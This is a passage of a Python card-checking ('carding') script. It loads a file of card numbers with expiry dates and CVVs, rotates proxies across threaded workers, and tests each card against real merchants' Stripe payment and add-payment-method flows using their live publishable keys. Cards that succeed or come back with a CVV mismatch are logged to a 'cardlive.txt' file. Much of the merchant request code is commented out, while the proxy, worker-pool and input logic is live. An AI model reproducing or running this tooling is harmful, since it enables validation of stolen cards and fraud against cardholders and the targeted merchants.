        #                 'key': 'pk_live_51ODisrGBTPf2yoVpPxcEgVB6X6usKuR7OEbTeTKv2wFZrwiUA3pgtj7xCFfm5U1l0ubrvyXQv9kVgxbQRAH3IHb700XmBPjxVf',
        #                 '_stripe_version': '2025-09-30.clover',
        #             }

        #             r = see.get(f'https://api.stripe.com/v1/payment_intents/{pi}', params=params, headers=headers, timeout=30)
        #             response_text = r.text

        #             try:
        #                 resp = json.loads(response_text)
        #             except Exception:
        #                 resp = {}

        #             err = resp.get("error") or {}

        #             status = resp.get("status") or gstr(response_text, '"status":"', '"')

        #             last = (err.get("payment_intent") or {}).get("last_payment_error") or {}

        #             decline_code = (
        #                 last.get("decline_code")
        #                 or last.get("code")
        #                 or err.get("decline_code")
        #                 or err.get("code")
        #                 or gstr(response_text, '"code": "', '"')
        #                 or gstr(response_text, '"decline_code": "', '"')
        #             )


        #             message = (
        #                 last.get("message")
        #                 or err.get("message")
        #                 or gstr(response_text, '"message": "', '"')
        #             )

        #             if decline_code:
        #                 safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}{decline_code.upper()}{LWHITE}: {LRED}{message}{Style.RESET_ALL}")
        #                 return False

        #             if status == "succeeded":
        #                 safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}APPROVED{LWHITE}: {LGREEN}Card charged.{Style.RESET_ALL}")
        #                 with file_lock:
        #                     with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                         f.write(f"{cc}|{mm}|{yy}|{cvv}|CHARGED\n")
        #                 return True

        #             if status == "requires_action":
        #                 safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LYELLOW}3DS{LWHITE}: {LYELLOW}Authentication not completed.{Style.RESET_ALL}")
        #                 return False




        # if message:
        #     if message == "The card's security code is incorrect.":
        #         safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LGREEN}LIVE{LWHITE}: {LGREEN}CVV mismatch.{Style.RESET_ALL}")
        #         with file_lock:
        #             with open("cardlive.txt", "a", encoding="utf-8") as f:
        #                 f.write(f"{cc}|{mm}|{yy}|{cvv}|INCORRECT_CVC" + "\n")
        #                 f.flush()
        #         return True


        #     safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}{result.upper()}{LWHITE}: {LRED}{message}{Style.RESET_ALL}")
        #     return False




        # safe_print(f"        {LWHITE}{cc}|{mm}|{yy}|{cvv} - {LRED}{result.upper()or response.status_code}{LWHITE}: {LRED}{message or "Unknown."}{Style.RESET_ALL}")
        # safe_print(response.text or r.text)
        # return False

        #     response_text = r.text
        #     try:
        #         resp = json.loads(response_text)
        #     except Exception:
        #         resp = {}

        #     err = resp.get("error") or {}
        #     si = err.get("setup_intent") or resp

        #     last = (
        #         (err.get("payment_intent") or {}).get("last_payment_error")
        #         or (si.get("last_setup_error") if isinstance(si, dict) else None)
        #         or err
        #         or {}
        #     )

        #     status = resp.get("status") or si.get("status")

        #     decline_code = last.get("decline_code") or last.get("code")
        #     message = last.get("message") or err.get("message")

        #     if decline_code:


        #     if status == "succeeded":


        #     if status == "requires_action":
        #         safe_print(f"     {LWHITE}{cc}|{mm}|{yy}|{cvv} - {YELLOW}THREE3DS{LWHITE}: {YELLOW}card asks for 2-step OTP (3Ds) verification.{Style.RESET_ALL}")
        #         return "3DS"

        #     else:
        #         safe_print(txt)
        # return False
        # pi_ = gstr(txt, 'PaymentIntentId":"', '"')
        # ClientSecret = gstr(txt, 'ClientSecret":"', '"')
        # StripeAccountId = gstr(txt, 'StripeAccountId":"', '"')
        # CustomerId = gstr(txt, 'CustomerId":"', '"')

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'en-US,en;q=0.6',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'user-agent': UserAgent,
        # }

        # data = {
        #     "return_url": "https://www.quincyfamilyrc.org/donate/",
        #     "payment_method_data[type]": "card",
        #     "payment_method_data[card][number]": cc,
        #     "payment_method_data[card][cvc]": cvv,
        #     "payment_method_data[card][exp_year]": yy,
        #     "payment_method_data[card][exp_month]": mm,
        #     "payment_method_data[billing_details][address][country]": "US",
        #     "payment_method_data[billing_details][address][postal_code]": zipcode,
        #     "payment_method_data[allow_redisplay]": "unspecified",
        #     "payment_method_data[pasted_fields]": "number,cvc",
        #     "payment_method_data[payment_user_agent]": "stripe.js/94528a98b2; stripe-js-v3/94528a98b2; payment-element",
        #     "payment_method_data[referrer]": "https://www.quincyfamilyrc.org",
        #     "payment_method_data[time_on_page]": "96177",
        #     "payment_method_data[client_attribution_metadata][client_session_id]": "5971098d-a3fa-4928-8fe0-4c3babdd1861",
        #     "payment_method_data[client_attribution_metadata][merchant_integration_source]": "elements",
        #     "payment_method_data[client_attribution_metadata][merchant_integration_subtype]": "payment-element",
        #     "payment_method_data[client_attribution_metadata][merchant_integration_version]": "2021",
        #     "payment_method_data[client_attribution_metadata][payment_intent_creation_flow]": "standard",
        #     "payment_method_data[client_attribution_metadata][payment_method_selection_flow]": "automatic",
        #     "payment_method_data[client_attribution_metadata][elements_session_config_id]": "08545f0c-5d60-481b-a5de-62341ce06cca",
        #     "payment_method_data[client_attribution_metadata][merchant_integration_additional_elements][0]": "payment",
        #     "payment_method_data[guid]": str(uuid.uuid4()),
        #     "payment_method_data[muid]": str(uuid.uuid4()),
        #     "payment_method_data[sid]": str(uuid.uuid4()),
        #     "expected_payment_method_type": "card",
        #     "use_stripe_sdk": "true",
        #     "key": APIKEY,
        #     "client_attribution_metadata[client_session_id]": "5971098d-a3fa-4928-8fe0-4c3babdd1861",
        #     "client_attribution_metadata[merchant_integration_source]": "elements",
        #     "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        #     "client_attribution_metadata[merchant_integration_version]": "2021",
        #     "client_attribution_metadata[payment_intent_creation_flow]": "standard",
        #     "client_attribution_metadata[payment_method_selection_flow]": "automatic",
        #     "client_attribution_metadata[elements_session_config_id]": "08545f0c-5d60-481b-a5de-62341ce06cca",
        #     "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
        #     "client_secret": ClientSecret
        # }
        # r = see.post(
        #     f'https://api.stripe.com/v1/payment_intents/{pi_}/confirm',
        #     headers=headers,
        #     data=data,
        # )




        #     safe_print(r.text, r.status_code)

        # headers = {
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'Cache-Control': 'no-cache',
        #     'Connection': 'keep-alive',
        #     'Pragma': 'no-cache',
        #     'Referer': 'https://www.livingkoko.com/my-account/',
        #     'Sec-Fetch-Dest': 'document',
        #     'Sec-Fetch-Mode': 'navigate',
        #     'Sec-Fetch-Site': 'same-origin',
        #     'Sec-Fetch-User': '?1',
        #     'Upgrade-Insecure-Requests': '1',
        #     'User-Agent': UserAgent,
        # }

        # r = see.get('https://www.livingkoko.com/my-account/', headers=headers, timeout=25)
        # txt = r.text.strip()
        # regN = gstr(txt, '"woocommerce-register-nonce" value="', '"')

        # headers = {
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'Cache-Control': 'no-cache',
        #     'Connection': 'keep-alive',
        #     'Content-Type': 'application/x-www-form-urlencoded',
        #     'Origin': 'https://www.livingkoko.com',
        #     'Pragma': 'no-cache',
        #     'Referer': 'https://www.livingkoko.com/my-account/',
        #     'Sec-Fetch-Dest': 'document',
        #     'Sec-Fetch-Mode': 'navigate',
        #     'Sec-Fetch-Site': 'same-origin',
        #     'Sec-Fetch-User': '?1',
        #     'Upgrade-Insecure-Requests': '1',
        #     'User-Agent': UserAgent,
        # }

        # data = {
        #     'email': email,
        #     'wc_order_attribution_source_type': 'referral',
        #     'wc_order_attribution_referrer': 'https://www.livingkoko.com.au/',
        #     'wc_order_attribution_utm_campaign': '(none)',
        #     'wc_order_attribution_utm_source': 'livingkoko.com.au',
        #     'wc_order_attribution_utm_medium': 'referral',
        #     'wc_order_attribution_utm_content': '/',
        #     'wc_order_attribution_utm_id': '(none)',
        #     'wc_order_attribution_utm_term': '(none)',
        #     'wc_order_attribution_utm_source_platform': '(none)',
        #     'wc_order_attribution_utm_creative_format': '(none)',
        #     'wc_order_attribution_utm_marketing_tactic': '(none)',
        #     'wc_order_attribution_session_entry': 'https://www.livingkoko.com/my-account/',
        #     'wc_order_attribution_session_start_time': today1,
        #     'wc_order_attribution_session_pages': '1',
        #     'wc_order_attribution_session_count': '1',
        #     'wc_order_attribution_user_agent': UserAgent,
        #     'woocommerce-register-nonce': regN,
        #     '_wp_http_referer': '/my-account/',
        #     'register': 'Register',
        # }

        # r = see.post('https://www.livingkoko.com/my-account/', headers=headers, data=data, timeout=25)

        # headers = {
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'Cache-Control': 'no-cache',
        #     'Connection': 'keep-alive',
        #     'Pragma': 'no-cache',
        #     'Referer': 'https://www.livingkoko.com/my-account/payment-methods/',
        #     'Sec-Fetch-Dest': 'document',
        #     'Sec-Fetch-Mode': 'navigate',
        #     'Sec-Fetch-Site': 'same-origin',
        #     'Sec-Fetch-User': '?1',
        #     'Upgrade-Insecure-Requests': '1',
        #     'User-Agent': UserAgent,
        # }

        # r = see.get('https://www.livingkoko.com/my-account/payment-method/', headers=headers, timeout=25)

        # headers = {
        #     'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        #     'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'Cache-Control': 'no-cache',
        #     'Connection': 'keep-alive',
        #     'Pragma': 'no-cache',
        #     'Referer': 'https://www.livingkoko.com/my-account/payment-methods/',
        #     'Sec-Fetch-Dest': 'document',
        #     'Sec-Fetch-Mode': 'navigate',
        #     'Sec-Fetch-Site': 'same-origin',
        #     'Sec-Fetch-User': '?1',
        #     'Upgrade-Insecure-Requests': '1',
        #     'User-Agent': UserAgent,
        # }

        # r = see.get('https://www.livingkoko.com/my-account/add-payment-method/', headers=headers, timeout=25)
        # txt = r.text.strip()
        # createSetupNonce = gstr(txt, '"createAndConfirmSetupIntentNonce":"', '"')

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'sec-fetch-dest': 'empty',
        #     'sec-fetch-mode': 'cors',
        #     'sec-fetch-site': 'same-site',
        #     'user-agent': UserAgent,
        # }

        # r = see.get(
        #     f'https://api.stripe.com/v1/elements/sessions?deferred_intent[mode]=setup&deferred_intent[currency]=aud&deferred_intent[payment_method_types][0]=card&deferred_intent[setup_future_usage]=off_session&currency=aud&key=pk_live_51J9iLhD5YfWVN2OoqkfGmWn7CMWEvCIDnGJwyj0TMwkI9XgdHqMdbWlHWjNKdiDt8U2ffL4SOjBQrkhSX7ZGCqpA00Jk4tbjLr&_stripe_version=2024-06-20&elements_init_source=stripe.elements&referrer_host=www.livingkoko.com&stripe_js_id={str(uuid.uuid4())}&locale=en&type=deferred_intent',
        #     headers=headers, timeout=25
        # )

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'sec-fetch-dest': 'empty',
        #     'sec-fetch-mode': 'cors',
        #     'sec-fetch-site': 'same-site',
        #     'sec-fetch-storage-access': 'active',
        #     'user-agent': UserAgent,
        # }

        # params = {
        #     'referrer_host': 'www.livingkoko.com',
        # }

        # r = see.get('https://merchant-ui-api.stripe.com/link/get-cookie', params=params, headers=headers, timeout=25)

        # headers = {
        #     'accept': 'application/json',
        #     'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'cache-control': 'no-cache',
        #     'content-type': 'application/x-www-form-urlencoded',
        #     'origin': 'https://js.stripe.com',
        #     'pragma': 'no-cache',
        #     'priority': 'u=1, i',
        #     'referer': 'https://js.stripe.com/',
        #     'sec-fetch-dest': 'empty',
        #     'sec-fetch-mode': 'cors',
        #     'sec-fetch-site': 'same-site',
        #     'user-agent': UserAgent,
        # }
        # data = {
        #     "type": "card",
        #     "card[number]": cc,
        #     "card[cvc]": cvv,
        #     "card[exp_year]": yy,
        #     "card[exp_month]": mm,
        #     "allow_redisplay": "unspecified",
        #     "billing_details[address][country]": "AU",
        #     "pasted_fields": "number",
        #     "payment_user_agent": "stripe.js/0541d8de1c; stripe-js-v3/0541d8de1c; payment-element; deferred-intent",
        #     "referrer": "https://www.livingkoko.com",
        #     "time_on_page": "26353",
        #     "client_attribution_metadata[client_session_id]": "737b0f3b-3a83-4677-8681-0c4850504956",
        #     "client_attribution_metadata[merchant_integration_source]": "elements",
        #     "client_attribution_metadata[merchant_integration_subtype]": "payment-element",
        #     "client_attribution_metadata[merchant_integration_version]": "2021",
        #     "client_attribution_metadata[payment_intent_creation_flow]": "deferred",
        #     "client_attribution_metadata[payment_method_selection_flow]": "merchant_specified",
        #     "client_attribution_metadata[elements_session_config_id]": "5a508981-19c4-44d5-891a-039531ebd250",
        #     "client_attribution_metadata[merchant_integration_additional_elements][0]": "payment",
        #     "guid": str(uuid.uuid4()),
        #     "muid": str(uuid.uuid4()),
        #     "sid": str(uuid.uuid4()),
        #     "key": "pk_live_51J9iLhD5YfWVN2OoqkfGmWn7CMWEvCIDnGJwyj0TMwkI9XgdHqMdbWlHWjNKdiDt8U2ffL4SOjBQrkhSX7ZGCqpA00Jk4tbjLr",
        #     "_stripe_version": "2024-06-20"
        # }

        # xr = see.post('https://api.stripe.com/v1/payment_methods', headers=headers, data=data, timeout=25)
        # txt = xr.text.strip()
        # idpm = gstr(txt, 'id": "', '"')
        # if not idpm:
        #     messga = gstr(txt, 'message": "', '"')
        #     safe_print(f"[{Fore.RED}DECLINED{Style.RESET_ALL}] {cc}|{mm}|{yy}|{cvv} | {messga}")
        #     return False

        # headers = {
        #     'Accept': '*/*',
        #     'Accept-Language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
        #     'Cache-Control': 'no-cache',
        #     'Connection': 'keep-alive',
        #     'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
        #     'Origin': 'https://www.livingkoko.com',
        #     'Pragma': 'no-cache',
        #     'Referer': 'https://www.livingkoko.com/my-account/add-payment-method/',
        #     'Sec-Fetch-Dest': 'empty',
        #     'Sec-Fetch-Mode': 'cors',
        #     'Sec-Fetch-Site': 'same-origin',
        #     'User-Agent': UserAgent,
        #     'X-Requested-With': 'XMLHttpRequest',
        # }

        # data = {
        #     'action': 'wc_stripe_create_and_confirm_setup_intent',
        #     'wc-stripe-payment-method': idpm,
        #     'wc-stripe-payment-type': 'card',
        #     '_ajax_nonce': createSetupNonce,
        # }

        # r3 = see.post('https://www.livingkoko.com/wp-admin/admin-ajax.php', headers=headers, data=data, timeout=25)
        # reszx = r3.text
        # try:
        #     res = r3.json()
        # except Exception:
        #     res = r3.text.strip()

        # data = ResponseNormalizer.normalize(res)

        # result = flow.handle(
        #     data,
        #     cc,
        #     mm,
        #     yy,
        #     cvv,
        #     filename="live.txt"
        # )

        # return result

        # data = res.get("data") or {}
        # status = data.get("status") or gstr(reszx, '"status":"', '"')

        # error_msg = data.get("error", {}).get("message") or gstr(reszx, 'message":"', '"')

        # if status == "succeeded":
        #     safe_print(
        #         f"    {GREEN}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{GREEN}APPROVED {WHITE}--> {GREEN}Card Approved.{RESET}"
        #     )
        #     return True

        # elif status == "requires_action":
        #     safe_print(
        #         f"    {YELLOW}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{YELLOW}THREE3DS {WHITE}--> {YELLOW}Card need requires action 3Ds.{RESET}"
        #     )
        #     return False

        # elif error_msg:
        #     safe_print(
        #         f"    {RED}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{RED}DECLINED {WHITE}--> {RED}{error_msg}{RESET}"
        #     )
        #     return False




        # return False

        # if "your card was declined" in txtlower:
        #     safe_print(
        #         f"    {RED}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{RED}{acode} {WHITE}--> {RED}Your card was declined.{RESET}"
        #     )

        #     return False

        # elif "your card number is incorrect" in txtlower:
        #     safe_print(
        #         f"    {RED}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{RED}{acode} {WHITE}--> {RED}Your card number is incorrect.{RESET}"
        #     )
        #     return False

        # elif "insufficient funds" in txtlower:
        #     safe_print(
        #         f"    {GREEN}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{GREEN}{acode} {WHITE}--> {GREEN}Your card has insufficient funds.{RESET}"
        #     )
        #     return True

        # else:
        #     safe_print(
        #         f"    {GREEN}⭢ {WHITE}{cc}|{mm}|{yy}|{cvv} <-- "
        #         f"{GREEN}{acode} {WHITE}--> {GREEN}Donation $1 Approved.{RESET}"
        #     )
        #     return True




        #     return True

        # else:


    except Exception as e:
        err = str(e).lower()

        status, reason = "REQUEST_ERROR", str(e)  # default

        if isinstance(e, requests.exceptions.ProxyError):
            if "402" in err:
                status, reason = "PROXY_PAYMENT_REQUIRED", "Proxy requires payment"
            elif "407" in err:
                status, reason = "PROXY_AUTH_REQUIRED", "Proxy authentication failed"
            elif "connection refused" in err:
                status, reason = "PROXY_REFUSED", "Proxy refused connection"
            else:
                status, reason = "PROXY_ERROR", "Proxy connection failed"

        elif isinstance(e, (requests.exceptions.ConnectTimeout,
                            requests.exceptions.ReadTimeout,
                            socket.timeout)):
            status, reason = "TIMEOUT", "Request timeout"

        elif isinstance(e, requests.exceptions.SSLError):
            status, reason = "SSL_ERROR", "SSL handshake failed"

        elif isinstance(e, requests.exceptions.ConnectionError):
            if "10054" in err:
                status, reason = "CONNECTION_RESET", "Connection reset by target"
            elif "refused" in err:
                status, reason = "CONNECTION_REFUSED", "Target refused connection"
            elif "aborted" in err:
                status, reason = "CONNECTION_ABORTED", "Connection aborted"
            else:
                status, reason = "CONNECTION_ERROR", "Connection failed"

        elif "name resolution" in err or "nodename nor servname" in err:
            status, reason = "DNS_ERROR", "Failed to resolve host"

        elif "429" in err:
            status, reason = "RATE_LIMIT", "Too many requests"

        safe_print(
            f"  {LWHITE}{cc}|{mm}|{yy}|{cvv} - "
            f"{LMAGENTA}ERROR{YELLOW}: {RED}{reason}{RESET}"
        )
        return None

    finally:
        see.close()


MAX_WORKERS = 2
THREADS_PER_WORKER = 4


def _load_proxies(proxy_input: str | None) -> List[str]:
    proxies: List[str] = []

    raw = (proxy_input or "").strip().strip('"').strip("'")

    if raw and os.path.isfile(raw):
        try:
            with open(raw, "r", encoding="utf-8") as f:
                lines = [x.strip() for x in f if x.strip()]
            proxies = [p for p in lines if parse_proxy(p)]
            if proxies:
                safe_print(
                    f"  {LCYAN}[PROXY FILE]{LWHITE} Loaded "
                    f"{LYELLOW}{len(proxies)}{LWHITE} proxies from {LWHITE}{raw}{RESET}"
                )
        except Exception:
            proxies = []


    if not proxies and os.path.isfile("proxy.txt"):
        try:
            with open("proxy.txt", "r", encoding="utf-8") as f:
                lines = [x.strip() for x in f if x.strip()]
            proxies = [p for p in lines if parse_proxy(p)]
            if proxies:
                safe_print(
                    f"  {LCYAN}[PROXY FILE]{LWHITE} Auto-loaded "
                    f"{LYELLOW}{len(proxies)}{LWHITE} proxies from {LWHITE}proxy.txt{RESET}"
                )
        except Exception:
            proxies = []


    if not proxies and raw and not os.path.isfile(raw):
        if parse_proxy(raw):
            proxies = [raw]

    return proxies


def start_worker_pool(lines, proxy):
    proxies = _load_proxies(proxy)

    if proxies:
        safe_print(
            f"  {LCYAN}[WORKER POOL]{LWHITE} Starting with "
            f"{LGREEN}{len(proxies)}{LWHITE} proxies × "
            f"{LYELLOW}{MAX_WORKERS * THREADS_PER_WORKER}{LWHITE} threads "
            f"(queue size: {len(lines)})"
        )
    else:
        safe_print(
            f"  {LCYAN}[WORKER POOL]{LWHITE} Starting {LYELLOW}{MAX_WORKERS}{LWHITE} threads "
            f"{LWHITE}(proxyless mode)"
        )
    safe_print(f"  {LBLACK}{'─' * 60}{RESET}")

    pool = WorkerPool(
        proxies=proxies,
        max_workers=MAX_WORKERS,
        threads_per_worker=THREADS_PER_WORKER,
        queue_size=len(lines) + 100,
        max_retries=2,
        timeout=20,
    )
    return pool.run(lines)


def main():
    os.system("cls" if os.name == "nt" else "clear")
    separator = f"{WHITE}        {'─' * 65}{RESET}"
    safe_print(BANB)

    try:
        # combo_path =r"card.txt"
        # proxy = ''
        combo_path = input(f" {CYAN}[!]{LWHITE}   Combo file (.txt, utf-8):{RED} ").strip().strip('"').strip("'")
        proxy = input(f" {CYAN}[!]{LWHITE}   Proxies list (proxy.txt):{RED} ").strip() or None

        if not combo_path or not combo_path.lower().endswith(".txt"):
            raise ValueError("Invalid combo file.")

        if not os.path.isfile(combo_path):
            raise FileNotFoundError("File not found.")

        try:
            with open(combo_path, "r", encoding="utf-8", errors="strict") as f:
                raw_lines = [x.strip() for x in f if x.strip()]
        except UnicodeDecodeError:
            raise ValueError("File must be UTF-8.")

        if not raw_lines:
            raise ValueError("File is empty.")

        seen = set()
        lines = []

        for line in raw_lines:
            parsed = parse_card(line)
            if not parsed:
                continue

            cc, mm, yy, cvv = parsed
            clean = f"{cc}|{mm}|{yy}|{cvv}"

            if clean not in seen:
                seen.add(clean)
                lines.append(clean)

        if not lines:
            raise ValueError("No valid combo found.")

        os.system("cls" if os.name == "nt" else "clear")
        safe_print(BANB)
        print()
        print(f"  {LCYAN}# Loaded   : {LWHITE}{len(lines)} cards{RESET}")
        print()
        print(f"  {LBLACK}{'─' * 60}{RESET}")


        start_worker_pool(lines, proxy)

    except KeyboardInterrupt:
        pass

    except Exception as e:
        print(f"[ERROR] {e}")
        input("Press ENTER to exit...")


if __name__ == "__main__":
    main()
